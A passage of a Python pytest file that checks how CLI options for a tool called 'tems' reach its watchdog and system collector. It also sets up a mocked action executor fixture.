    monkeypatch.setattr(cli_module, "Watchdog", RecordingWatchdog)
    result = runner.invoke(app, [
        "run", "--config", str(policy_path), "--synthetic", "--no-dashboard", "--watchdog",
        "--audit-log", str(tmp_path / "a.jsonl"), "--behavior-rules", str(RULES_PATH),
        "--launch-interval", "0.02", "--behavior-rate", "0.1", "--no-behavior",
    ])  # fmt: skip
    assert result.exit_code == 0, result.output
    args = captured["args"]
    for expected in (["--behavior-rules", str(RULES_PATH)], ["--launch-interval", "0.02"],
                     ["--behavior-rate", "0.1"]):  # fmt: skip
        assert any(args[i : i + 2] == expected for i in range(len(args))), args
    assert "--no-behavior" in args


def test_launch_interval_reaches_the_system_collector(monkeypatch):
    import tems.cli as cli_module

    made = {}
    monkeypatch.setattr(
        cli_module.registry, "create_collector", lambda name, **kw: made.update(name=name, **kw)
    )
    cli_module._make_collector("system", 0, launch_interval=0.02)
    assert made == {"name": "system", "launch_interval": 0.02}


@pytest.fixture
def executor_cls(mock_executor):
    from unittest.mock import MagicMock, patch

    cls = MagicMock(return_value=mock_executor)
    cls.return_value.has_privileges.return_value = True
    with patch("tems.cli.ActionExecutor", cls):
        yield cls
